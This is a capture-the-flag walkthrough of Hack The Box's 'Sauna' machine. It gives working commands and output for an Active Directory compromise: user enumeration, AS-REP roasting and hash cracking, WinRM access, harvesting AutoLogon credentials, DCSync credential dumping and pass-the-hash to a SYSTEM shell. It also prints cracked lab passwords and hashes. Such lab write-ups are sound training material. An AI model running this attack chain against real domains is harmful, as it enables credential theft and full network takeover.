# Sauna

[Machine link](https://app.hackthebox.com/machines/Sauna)

![Machine Badge](https://img.shields.io/badge/Machine-Sauna-green)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value                                                                                                                                      |
| ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| **OS**           | Windows                                                                                                                                    |
| **Difficulty**   | Easy                                                                                                                                       |
| **Release Date** | 2020-02-15                                                                                                                                 |
| **Retire Date**  | 2020-07-18                                                                                                                                 |
| **IP**           | `10.129.95.180`                                                                                                                            |
| **Techniques**   | Username enumeration (`kerbrute`), AS-REP Roasting (`GetNPUsers.py` / `hashcat`), WinRM (`evil-winrm`), AutoLogon registry creds (`winPEAS`), BloodHound (`SharpHound`), DCSync (`impacket-secretsdump`), Pass-the-Hash (`impacket-psexec`) |
| **Tags**         | `#windows` `#activedirectory` `#asreproast` `#dcsync` `#pth` `#winpeas`                                                                    |

---

## Summary

**Sauna** is an easy Windows machine featuring Active Directory enumeration and exploitation. Candidate usernames are derived from employee full names listed on the bank website, enabling an **AS-REP Roasting** attack against an account (`fsmith`) that doesn't require Kerberos pre-authentication. Cracking the returned hash offline recovers `fsmith`'s password, granting WinRM access. Running `winPEAS` uncovers plaintext `AutoLogon` registry credentials for `svc_loanmanager`, and `BloodHound` reveals that this account holds the `DS-Replication-Get-Changes-All` extended right—allowing a **DCSync** attack to dump the Domain Administrator's NTLM hash and obtain a `NT AUTHORITY\SYSTEM` shell via Impacket's `psexec.py`.

---

## Enumeration

### Nmap Scan

```console
sudo nmap -sC -sV 10.129.95.180
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-28 15:42 +0100
Nmap scan report for 10.129.95.180
Host is up (0.53s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Egotistical Bank :: Home
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-28 21:43:39Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows
```

### Task 1

**What is the name of the HTML file that reveals the names of users working at the target company?**

**ans:** `about.html`

### Task 2

**Which user has Kerberos Pre-Authentication disabled?**

```console
vim user.txt
cat user.txt
FergusSmith
Fsmith
ShaunCoins
Scoins
HugoBear
Hbear
BowieTaylor
Btaylor
SophieDriver
Sdriver
StevenKerb
SKerb
```

Download kerbrute `https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64`

```console
_ cp Downloads/kerbrute_linux_amd64 /opt
cp: cannot create regular file '/opt/kerbrute_linux_amd64': Permission denied
_ sudo cp Downloads/kerbrute_linux_amd64 /opt
_ ls /opt
'Deskreen CE'   gologin   google   jwt_tool   kerbrute_linux_amd64   kiterunner   libreoffice26.2   microsoft   nekoray   nordvpn-gui   OpenCode   Postman   Telegram   v2rayN
_ chmod +x /opt/kerbrute_linux_amd64
chmod: changing permissions of '/opt/kerbrute_linux_amd64': Operation not permitted
_ sudo chmod +x /opt/kerbrute_linux_amd64
/opt/kerbrute_linux_amd64 userenum --dc 10.129.95.180 -d EGOTISTICAL-BANK.LOCAL user.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 12/28/26 - Ronnie Flathers @ropnop

2026/12/28 17:05:06 >  Using KDC(s):
2026/12/28 17:05:06 >   10.129.95.180:88

2026/12/28 17:05:06 >  [+] VALID USERNAME:       Fsmith@EGOTISTICAL-BANK.LOCAL
2026/12/28 17:05:06 >  Done! Tested 12 usernames (1 valid) in 0.304 seconds
```

**ans:** `fsmith`

### Task 3

**What is the hash format returned from this AS-REP Roasting attack? Given the answer as the string between the first and third $ characters, including the $.**

```console
_ echo "10.129.95.180 EGOTISTICAL-BANK.LOCAL" | sudo tee -a /etc/hosts
10.129.95.180 EGOTISTICAL-BANK.LOCAL

_ GetNPUsers.py EGOTISTICAL-BANK.LOCAL/fsmith
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

Password:
[*] Cannot authenticate fsmith, getting its TGT
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:c58d936a649b7d2c4e11fb11f56c3062$d6ac9984ad870cf657fec10a749e276b0f3fa7898a78e2a1707103fde58d603822909cfe2d8e203c27f247c8a792407e0ccf89f06f6d6c22f44967ced16bef7ab8
f56968606f30559f61cef4464badadc0baace44c3a93d6084ea31c83e438c91fb5b58ed96138cab7ff67b48e09b15a44b4c10124399b249e2e0e0f0c1686688dc2dc48da15e49f9b7af37ef7c4651c590ed2c85acfbf131bdc57ccf6dea27fb7cf1085cd427e150
9e7b1e66816c78dda0b74c02384e699f182278fe79678d746746e13cc7efda2cdeb3acb66d97c588bb88dd06b31ba539465a62a21f80eb2932c5c9a63be81c0515590c13b733876a1048bde52cb3d8072df7bf92a521822
```

**ans:** `$krb5asrep$23$`

### Task 4

**What is the password of the user fsmith?**

```console
 hashcat --example-hashes | less
```

Then run `/asrep` to get the hash mode

```console
Hash mode #18200
  Name................: Kerberos 5, etype 23, AS-REP
  Category............: Network Protocol
  Slow.Hash...........: No
  Deprecated..........: No
  Deprecated.Notice...: N/A
  Password.Type.......: plain
  Password.Len.Min....: 0
  Password.Len.Max....: 256
  Salt.Type...........: Embedded
  Salt.Len.Min........: 0
  Salt.Len.Max........: 256
  Kernel.Type(s)......: pure, optimized
  Example.Hash.Format.: plain
  Example.Hash........: $krb5asrep$23$user@domain.com:3e156ada591263b8a...102ac [Truncated, use --mach for full length]
  Example.Pass........: hashcat
  Benchmark.Mask......: ?a?a?a?a?a?a?a
  Autodetect.Enabled..: Yes
  Self.Test.Enabled...: Yes
  Potfile.Enabled.....: Yes
  Keep.Guessing.......: No
  Custom.Plugin.......: No
  Plaintext.Encoding..: ASCII, HEX
```

```console
hashcat -m 18200 -a 0 sauna.txt /usr/share/wordlists/rockyou.txt


Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:c58d936a649b7d2c4e11fb11f56c3062$d6ac9984ad870cf657fec10a749e276b0f3fa7898a78e2a1707103fde58d603822909cfe2d8e203c27f247c8a792407e0ccf89f06f6d6c22f44967ced16bef7ab8
f56968606f30559f61cef4464badadc0baace44c3a93d6084ea31c83e438c91fb5b58ed96138cab7ff67b48e09b15a44b4c10124399b249e2e0e0f0c1686688dc2dc48da15e49f9b7af37ef7c4651c590ed2c85acfbf131bdc57ccf6dea27fb7cf1085cd427e150
9e7b1e66816c78dda0b74c02384e699f182278fe79678d746746e13cc7efda2cdeb3acb66d97c588bb88dd06b31ba539465a62a21f80eb2932c5c9a63be81c0515590c13b733876a1048bde52cb3d8072df7bf92a521822:Thestrokes23
```

**ans:** `Thestrokes23`

### Task 5

**Now that you have a valid set of credentials, on what port can you connect to the machine and get an interactive shell?**

WinRM's port:

**ans:** `5985`

### Task 6: User Flag

Connect via WinRM with `fsmith`'s credentials:

```console
evil-winrm -i EGOTISTICAL-BANK.LOCAL -u fsmith -p Thestrokes23
Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\FSmith\Documents> dir
*Evil-WinRM* PS C:\Users\FSmith\Documents> cd ..
*Evil-WinRM* PS C:\Users\FSmith> dir


    Directory: C:\Users\FSmith


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        1/23/2020  10:01 AM                Desktop
d-r---        1/24/2020  10:40 AM                Documents
d-r---        9/15/2018  12:19 AM                Downloads
d-r---        9/15/2018  12:19 AM                Favorites
d-r---        9/15/2018  12:19 AM                Links
d-r---        9/15/2018  12:19 AM                Music
d-r---        9/15/2018  12:19 AM                Pictures
d-----        9/15/2018  12:19 AM                Saved Games
d-r---        9/15/2018  12:19 AM                Videos


*Evil-WinRM* PS C:\Users\FSmith> cd "C:/Users/FSmith/Desktop/"
*Evil-WinRM* PS C:\Users\FSmith\Desktop> dir


    Directory: C:\Users\FSmith\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/28/2026   1:37 PM             34 user.txt


*Evil-WinRM* PS C:\Users\FSmith\Desktop> type "C:/Users/FSmith/Desktop/user.txt"
aca6…f418
```

### Task 7

**What user is configured to autologin?**

Download `winPEAS` (`https://github.com/peass-ng/PEASS-ng/releases/download/20261228-09a5ca5e/winPEASx64.exe`), upload it to the target, and run it. I set up a Python HTTP server on my local machine, then download the file on the target:

```console
*Evil-WinRM* PS C:\Users\FSmith\Desktop> wget http://10.10.15.70:8000/winPEASx64.exe -outfile winpeas.exe
*Evil-WinRM* PS C:\Users\FSmith\Desktop> "C:/Users/FSmith/Desktop/winpeas.exe"
C:/Users/FSmith/Desktop/winpeas.exe
*Evil-WinRM* PS C:\Users\FSmith\Desktop> C:/Users/FSmith/Desktop/winpeas.exe
 [!] If you want to run the file analysis checks (search sensitive information in files), you need to specify the 'fileanalysis' or 'all' argument. Note that this search might take several minutes. For help,
 run winpeass.exe --help
ANSI color bit for Windows is not set. If you are executing this from a Windows terminal inside the host you should run 'REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new C
MD
Long paths are disabled, so the maximum length of a path supported is 260 chars (this may cause false negatives when looking for files). If you are admin, you can enable it with 'REG ADD HKLM\SYSTEM\CurrentC
ontrolSet\Control\FileSystem /v LongPathsEnabled /t REG_DWORD /d 1' and then start a new CMD

               ((((((((((((((((((((((((((((((((
        (((((((((((((((((((((((((((((((((((((((((((
      ((((((((((((((**********/##########(((((((((((((
    ((((((((((((********************/#######(((((((((((
    ((((((((******************/@@@@@/****######((((((((((
    ((((((********************@@@@@@@@@@/***,####((((((((((
    (((((********************/@@@@@%@@@@/********##(((((((((
    (((############*********/%@@@@@@@@@/************((((((((
    ((##################(/******/@@@@@/***************((((((
    ((#########################(/**********************(((((
    ((##############################(/*****************(((((
    ((###################################(/************(((((
    ((#######################################(*********(((((
    ((#######(,.***.,(###################(..***.*******(((((
    ((#######*(#####((##################((######/(*****(((((
    ((###################(/***********(##############()(((((
    (((#####################/*******(################)((((((
    ((((############################################)((((((
    (((((##########################################)(((((((
    ((((((########################################)(((((((
    ((((((((####################################)((((((((
    (((((((((#################################)(((((((((
        ((((((((((##########################)(((((((((
              ((((((((((((((((((((((((((((((((((((((
                 ((((((((((((((((((((((((((((((

ADVISORY: winpeas should be used for authorized penetration testing and/or educational purposes only. Any misuse of this software will not be the responsibility of the author or of any other collaborator. Us
e it at your own devices and/or with the device owner's permission.

  WinPEAS-ng by @hacktricks_live
...
___________ Looking for AutoLogon credentials (T1552.002)
    Plaintext AutoLogon password found in Winlogon registry values
    DefaultDomainName             :  EGOTISTICALBANK
    DefaultUserName               :  EGOTISTICALBANK\svc_loanmanager
    DefaultPassword               :  Moneymakestheworldgoround!
```

**ans:** `svc_loanmanager`

### Task 8

**What is the password of the svc_loanmanager user?**

**ans:** `Moneymakestheworldgoround!`

### Task 9

**What is the dangerous permission does Bloodhound show the svc_loanmanager user has over the domain? If there is more than one permission, give the longest.**

Download SharpHound from `https://github.com/SpecterOps/BloodHound-Legacy/blob/master/Collectors/SharpHound.exe` upload to the victim server and run to get the graph zip

```console
*Evil-WinRM* PS C:\Users\FSmith\Desktop> upload /home/dreamer/SharpHound.exe

Info: Uploading /home/dreamer/SharpHound.exe to C:\Users\FSmith\Desktop\SharpHound.exe

Data: 1395368 bytes of 1395368 bytes copied

Info: Upload successful!
*Evil-WinRM* PS C:\Users\FSmith\Desktop> C:/Users/FSmith/Desktop/SharpHound.exe
2026-12-28T17:25:33.5776707-08:00|INFORMATION|This version of SharpHound is compatible with the 4.3.1 Release of BloodHound
2026-12-28T17:25:33.7182953-08:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-12-28T17:25:33.7339210-08:00|INFORMATION|Initializing SharpHound at 5:25 PM on 12/28/2026
2026-12-28T17:25:33.8745431-08:00|INFORMATION|[CommonLib LDAPUtils]Found usable Domain Controller for EGOTISTICAL-BANK.LOCAL : SAUNA.EGOTISTICAL-BANK.LOCAL
2026-12-28T17:25:57.9839208-08:00|INFORMATION|Flags: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-12-28T17:25:58.2807940-08:00|INFORMATION|Beginning LDAP search for EGOTISTICAL-BANK.LOCAL
2026-12-28T17:25:58.3276698-08:00|INFORMATION|Producer has finished, closing LDAP channel
2026-12-28T17:25:58.3276698-08:00|INFORMATION|LDAP channel closed, waiting for consumers
2026-12-28T17:26:28.5308535-08:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 35 MB RAM
2026-12-28T17:26:58.5465983-08:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 36 MB RAM
2026-12-28T17:27:07.9214229-08:00|INFORMATION|Consumers finished, closing output channel
2026-12-28T17:27:07.9683011-08:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2026-12-28T17:27:08.2182967-08:00|INFORMATION|Status: 94 objects finished (+94 1.362319)/s -- Using 42 MB RAM
2026-12-28T17:27:08.2182967-08:00|INFORMATION|Enumeration finished in 00:01:09.9375989
2026-12-28T17:27:08.2965199-08:00|INFORMATION|Saving cache with stats: 53 ID to type mappings.
 53 name to SID mappings.
 0 machine sid mappings.
 2 sid to domain mappings.
 0 global catalog mappings.
2026-12-28T17:27:08.3120567-08:00|INFORMATION|SharpHound Enumeration Completed at 5:27 PM on 12/28/2026! Happy Graphing!
*Evil-WinRM* PS C:\Users\FSmith\Desktop> dir


    Directory: C:\Users\FSmith\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/28/2026   5:27 PM          11548 20261228172707_BloodHound.zip
-a----       12/28/2026   5:25 PM        1046528 SharpHound.exe
-ar---       12/28/2026   1:37 PM             34 user.txt
-a----       12/28/2026   4:54 PM       12066816 winpeas.exe
-a----       12/28/2026   5:27 PM           8601 ZDFkMDEyYjYtMmE1ZS00YmY3LTk0OWItYTM2OWVmMjc5NDVk.bin
```

Then download it to your local machine

```console
*Evil-WinRM* PS C:\Users\FSmith\Desktop> download C:/Users/FSmith/Desktop/20261228172707_BloodHound.zip

Info: Downloading C:/Users/FSmith/Desktop/20261228172707_BloodHound.zip to 20261228172707_BloodHound.zip

Info: Download successful!
*Evil-WinRM* PS C:\Users\FSmith\Desktop> Info: Download successful!
```

Then run bloodhound locally to view the graph

```console
bloodhound-start
 [+] BloodHound is set up

┐─(Message from Kali developers)
│
│ [*] Web UI: http://127.0.0.1:8080
│ [i] You might need to refresh your browser once it opens
│
│  Default credentials:
│    user: admin
│    password: admin
│
```

**ans:** `GetChangesAll`

### Task 10

**You know that the user svc_loanmanager is able to perform a DCSync attack. By doing so, you will get the hash for the Administrator user. What is the common name of the attack that allows users to authenticate with their hashes instead of cleartext passwords?**

**ans:** `Pass the Hash`

### Root Flag

Perform a DCSync attack with `impacket-secretsdump` as `svc_loanmgr`, then Pass-the-Hash with `impacket-psexec` to obtain a `SYSTEM` shell:

```console
_ impacket-secretsdump 'svc_loanmgr:Moneymakestheworldgoround!@10.129.95.180'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:4a8899428cad97676ff802229e466e2c:::
EGOTISTICAL-BANK.LOCAL\HSmith:1103:aad3b435b51404eeaad3b435b51404ee:58a52d36c84fb7f5f1beab9a201db1dd:::
EGOTISTICAL-BANK.LOCAL\FSmith:1105:aad3b435b51404eeaad3b435b51404ee:58a52d36c84fb7f5f1beab9a201db1dd:::
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:1108:aad3b435b51404eeaad3b435b51404ee:9cb31797c39a9b170b04058ba2bba48c:::
SAUNA$:1000:aad3b435b51404eeaad3b435b51404ee:fc550406429daae92d19e8f51c22769b:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:42ee4a7abee32410f470fed37ae9660535ac56eeb73928ec783b015d623fc657
Administrator:aes128-cts-hmac-sha1-96:a9f3769c592a8a231c3c972c4050be4e
Administrator:des-cbc-md5:fb8f321c64cea87f
krbtgt:aes256-cts-hmac-sha1-96:83c18194bf8bd3949d4d0d94584b868b9d5f2a54d3d6f3012fe0921585519f24
krbtgt:aes128-cts-hmac-sha1-96:c824894df4c4c621394c079b42032fa9
krbtgt:des-cbc-md5:c170d5dc3edfc1d9
EGOTISTICAL-BANK.LOCAL\HSmith:aes256-cts-hmac-sha1-96:5875ff00ac5e82869de5143417dc51e2a7acefae665f50ed840a112f15963324
EGOTISTICAL-BANK.LOCAL\HSmith:aes128-cts-hmac-sha1-96:909929b037d273e6a8828c362faa59e9
EGOTISTICAL-BANK.LOCAL\HSmith:des-cbc-md5:1c73b99168d3f8c7
EGOTISTICAL-BANK.LOCAL\FSmith:aes256-cts-hmac-sha1-96:8bb69cf20ac8e4dddb4b8065d6d622ec805848922026586878422af67ebd61e2
EGOTISTICAL-BANK.LOCAL\FSmith:aes128-cts-hmac-sha1-96:6c6b07440ed43f8d15e671846d5b843b
EGOTISTICAL-BANK.LOCAL\FSmith:des-cbc-md5:b50e02ab0d85f76b
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes256-cts-hmac-sha1-96:6f7fd4e71acd990a534bf98df1cb8be43cb476b00a8b4495e2538cff2efaacba
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes128-cts-hmac-sha1-96:8ea32a31a1e22cb272870d79ca6d972c
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:des-cbc-md5:2a896d16c28cf4a2
SAUNA$:aes256-cts-hmac-sha1-96:dbcc091bc00825eab697567d8ff39364743c8353107448eb21aacc7c89e8ee2f
SAUNA$:aes128-cts-hmac-sha1-96:9bcf2d127cced05b37eff0b3f8fb3862
SAUNA$:des-cbc-md5:75da3d928f52c7a8
[*] Cleaning up...
_ crackmapexec smb 10.129.95.180 -u Administrator --hash "aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e"
SMB         10.129.95.180   445    SAUNA            [*] Windows 10 / Server 2019 Build 17763 x64 (name:SAUNA) (domain:EGOTISTICAL-BANK.LOCAL) (signing:True) (SMBv1:False)
SMB         10.129.95.180   445    SAUNA            [+] EGOTISTICAL-BANK.LOCAL\Administrator:823452073d75b9d1cf70ebdf86c7f98e (Pwn3d!)

_ impacket-psexec -hashes "aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e" -dc-ip 10.129.95.180 Administrator@10.129.95.180
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on 10.129.95.180.....
[*] Found writable share ADMIN$
[*] Uploading file TVaPGwvY.exe
[*] Opening SVCManager on 10.129.95.180.....
[*] Creating service cdKi on 10.129.95.180.....
[*] Starting service cdKi.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.973]
(c) 2018 Microsoft Corporation. All rights reserved.
C:\Windows\system32> cd ../..

C:\> dir
 Volume in drive C has no label.
 Volume Serial Number is 489C-D8FC

 Directory of C:\

01/23/2020  08:48 AM    <DIR>          inetpub
09/14/2018  11:19 PM    <DIR>          PerfLogs
07/13/2021  09:54 AM    <DIR>          Program Files
01/23/2020  03:11 PM    <DIR>          Program Files (x86)
01/24/2020  04:05 PM    <DIR>          Users
12/28/2026  05:05 PM    <DIR>          Windows
               0 File(s)              0 bytes
               6 Dir(s)   7,804,239,872 bytes free

C:\> cd Users

C:\Users> cd Administrator
C:\Users\Administrator> cd Desktop

C:\Users\Administrator\Desktop> dir
 Volume in drive C has no label.
 Volume Serial Number is 489C-D8FC

 Directory of C:\Users\Administrator\Desktop

07/14/2021  02:35 PM    <DIR>          .
07/14/2021  02:35 PM    <DIR>          ..
12/28/2026  01:37 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   7,804,129,280 bytes free

C:\Users\Administrator\Desktop> type root.txt
f4bf…33f8
```
